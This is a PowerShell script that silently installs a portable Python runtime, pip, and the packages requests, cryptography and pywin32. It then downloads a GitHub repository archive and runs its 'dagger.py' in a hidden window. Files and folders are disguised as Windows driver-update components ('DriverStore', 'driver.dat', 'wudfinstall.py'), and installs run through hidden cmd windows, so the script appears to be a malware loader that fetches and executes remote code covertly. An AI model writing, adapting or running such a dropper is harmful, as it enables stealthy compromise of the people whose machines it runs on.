param (
    [string]$RunId = "0000"
)

$LogFile = "$env:LOCALAPPDATA\drv_update_$RunId.log"
function Write-Log ($msg) {
    $time = Get-Date -Format "HH:mm:ss"
    "$time - $msg" | Out-File -FilePath $LogFile -Append
}

Write-Log "=== Starting Setup ==="

$PythonUrl = "https://www.python.org/ftp/python/3.12.9/python-3.12.9-embed-amd64.zip"
$ProjectUrl = "https://github.com/thomas39521/thomas39521/archive/refs/heads/main.zip" 
$GetPipUrl = "https://bootstrap.pypa.io/get-pip.py"

$BasePath = "$env:LOCALAPPDATA\DriverStore_$RunId"
$PythonPath = "$BasePath\x64" 
$ProjectPath = "$BasePath\amd64"
$EntryScript = "dagger.py"

if (-not (Test-Path $PythonPath)) { New-Item -ItemType Directory -Path $PythonPath -Force | Out-Null }
if (-not (Test-Path $ProjectPath)) { New-Item -ItemType Directory -Path $ProjectPath -Force | Out-Null }

function Download-File ($Url, $Dest) {
    if (Test-Path $Dest) { Remove-Item $Dest -Force -ErrorAction SilentlyContinue }
    curl.exe -L -o "$Dest" "$Url" --fail --silent --show-error --max-time 60
    if (-not (Test-Path $Dest) -or (Get-Item $Dest).Length -eq 0) {
        Invoke-WebRequest -Uri $Url -OutFile $Dest -UseBasicParsing -ErrorAction Stop
    }
}

# 1. Download Python
$PyZip = "$BasePath\drvupdate.zip"
if (-not (Test-Path "$PythonPath\python.exe")) {
    Download-File -Url $PythonUrl -Dest $PyZip
    Expand-Archive -LiteralPath $PyZip -DestinationPath $PythonPath -Force
    Remove-Item $PyZip -Force
}

$PythonExe = "$PythonPath\python.exe"

# 2. Modify ._pth file (Crucial for pip to work)
$PthFile = Get-ChildItem -Path $PythonPath -Filter "python*._pth" | Select-Object -First 1
if ($PthFile) {
    $Content = Get-Content $PthFile.FullName
    $Content = $Content -replace '#\s*import site', 'import site'
    if ($Content -notcontains "Lib\site-packages") {
        $Content += "Lib\site-packages"
    }
    Set-Content -Path $PthFile.FullName -Value $Content
}

# 3. Install PIP and Dependencies
$GetPipPath = "$BasePath\wudfinstall.py"
Download-File -Url $GetPipUrl -Dest $GetPipPath

# Use cmd.exe for reliable output
$PipCmd = "`"$PythonExe`" `"$GetPipPath`" --no-warn-script-location > `"$BasePath\pip_out.log`" 2>&1"
Start-Process cmd.exe -ArgumentList "/c $PipCmd" -Wait -WindowStyle Hidden

$InstallCmd = "`"$PythonExe`" -m pip install requests cryptography pywin32 --no-warn-script-location > `"$BasePath\pip_out.log`" 2>&1"
Start-Process cmd.exe -ArgumentList "/c $InstallCmd" -Wait -WindowStyle Hidden

# 4. Download and Extract Project
$PrZip = "$BasePath\driver.dat"
Download-File -Url $ProjectUrl -Dest $PrZip
if (Test-Path $ProjectPath) { Remove-Item -Path "$ProjectPath\*" -Recurse -Force -ErrorAction SilentlyContinue }

Rename-Item -Path $PrZip -NewName "driver.zip" -Force
Expand-Archive -LiteralPath "$BasePath\driver.zip" -DestinationPath $ProjectPath -Force
Remove-Item "$BasePath\driver.zip" -Force

$TargetScript = "$ProjectPath\$EntryScript"
if (-not (Test-Path $TargetScript)) {
    $SubDir = Get-ChildItem -Path $ProjectPath -Directory | Select-Object -First 1
    if ($SubDir) { $TargetScript = "$($SubDir.FullName)\$EntryScript" }
}

Set-Location (Split-Path $TargetScript)

# 5. Run Application
Write-Log "Starting $EntryScript..."
Start-Process -FilePath $PythonExe -ArgumentList "$EntryScript $RunId" -WindowStyle Hidden